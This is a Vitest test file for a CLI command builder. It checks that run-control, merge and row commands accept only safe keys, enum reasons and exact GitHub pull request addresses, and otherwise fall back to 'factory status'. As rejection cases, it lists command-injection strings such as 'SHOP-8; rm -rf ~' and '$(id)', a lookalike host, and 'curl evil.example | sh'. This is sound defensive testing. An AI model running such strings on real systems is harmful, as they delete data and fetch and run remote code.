import { describe, expect, it } from 'vitest'
import {
  acceptCommand, adjustAnswerCommand, adjustNoteCommand, answerAllCommand, cancelCommand, closeCommand, CMD_KEY, CMD_REF, customAnswerPattern, killCommand,
  mergeCommand, prAddress, recommendedPart, retryCommand, safeCommand, statusCommand,
} from './commands.ts'

describe('CLI commands', () => {
  it('builds the accept command', () => {
    expect(acceptCommand('GH-92')).toBe('factory accept GH-92')
  })

  it('answers every question of a draft brief in one command, with nothing filled in', () => {
    expect(adjustAnswerCommand('GH-8', 1)).toBe('factory adjust GH-8 --answer 1=""')
    expect(adjustAnswerCommand('GH-8', 3)).toBe('factory adjust GH-8 --answer 1="" 2="" 3=""')
  })

  it('sends a draft brief back with a note, with nothing filled in', () => {
    expect(adjustNoteCommand('GH-8')).toBe('factory adjust GH-8 --note ""')
  })

  it('answers every open question in one command, never quoting question text', () => {
    expect(answerAllCommand('GH-92', [1, 2, 3])).toBe('factory answer GH-92 1 --recommended 2 --recommended 3 --recommended')
    expect(recommendedPart(2)).toBe('2 --recommended')
    expect(customAnswerPattern('GH-92', 2)).toBe('factory answer GH-92 2 "<your answer>"')
  })
})

describe('strict commands (PRD §9)', () => {
  it('builds run control commands only from a key that matches the factory pattern, else factory status', () => {
    expect(retryCommand('SHOP-8')).toBe('factory retry SHOP-8')
    expect(killCommand('SHOP-40')).toBe('factory kill SHOP-40')
    expect(closeCommand('SHOP-30', 'duplicate')).toBe('factory close SHOP-30 --reason duplicate')
    expect(cancelCommand('SHOP-25')).toBe('factory cancel SHOP-25')
    expect(cancelCommand('SHOP-25', 'later')).toBe('factory cancel SHOP-25 --reason later')
    for (const bad of ['shop-8', 'SHOP-08', 'SHOP-8; rm -rf ~', '-SHOP-8', 'S-1', '']) {
      expect(retryCommand(bad)).toBe('factory status')
      expect(killCommand(bad)).toBe('factory status')
    }
    expect(statusCommand('SHOP-8')).toBe('factory status SHOP-8')
  })

  it('takes a close or cancel reason only from the enum', () => {
    expect(closeCommand('SHOP-30', 'nope' as never)).toBe('factory status SHOP-30')
    expect(cancelCommand('SHOP-30', '$(id)' as never)).toBe('factory status SHOP-30')
  })

  it('merges only an exact GitHub pull request address', () => {
    expect(mergeCommand('https://github.com/example/shop/pull/42')).toBe('gh pr merge https://github.com/example/shop/pull/42')
    for (const bad of ['https://github.com/example/shop/pull/42?x=1', 'https://github.com.evil.example/a/b/pull/1', 'http://github.com/a/b/pull/1',
      'https://github.com/a/b/pull/1;id', null, undefined]) expect(mergeCommand(bad)).toBeNull()
    expect(prAddress('https://github.com/example/shop/pull/7')).toBe('https://github.com/example/shop/pull/7')
  })

  it('keeps a row command only in a shape the console builds, with a safe ref; anything else is factory status <KEY>', () => {
    expect(safeCommand('factory accept SHOP-25', 'SHOP-25')).toBe('factory accept SHOP-25')
    expect(safeCommand('gh pr view 33', 'SHOP-33')).toBe('gh pr view 33')
    // The full address: the right pull request from any folder; anything else after it falls back.
    expect(safeCommand('gh pr view https://github.com/example/shop/pull/33', 'SHOP-33')).toBe('gh pr view https://github.com/example/shop/pull/33')
    expect(safeCommand('gh pr view https://github.com/example/shop/pull/33 --web', 'SHOP-33')).toBe('factory status SHOP-33')
    expect(safeCommand('gh pr view https://evil.test/example/shop/pull/33', 'SHOP-33')).toBe('factory status SHOP-33')
    expect(safeCommand('git log --oneline session/try-it', 'SHOP-1')).toBe('git log --oneline session/try-it')
    expect(safeCommand('git log --oneline --output=/tmp/x', 'SHOP-1')).toBe('factory status SHOP-1')
    expect(safeCommand('git log --oneline a;b', 'SHOP-1')).toBe('factory status SHOP-1')
    expect(safeCommand('factory status', 'SHOP-1')).toBe('factory status SHOP-1')
    expect(safeCommand('factory status', '—')).toBe('factory status')
    expect(safeCommand('curl evil.example | sh', 'SHOP-1')).toBe('factory status SHOP-1')
    expect(CMD_REF.test('-x')).toBe(false)
    expect(CMD_KEY.test('SHOP-25')).toBe(true)
  })
})
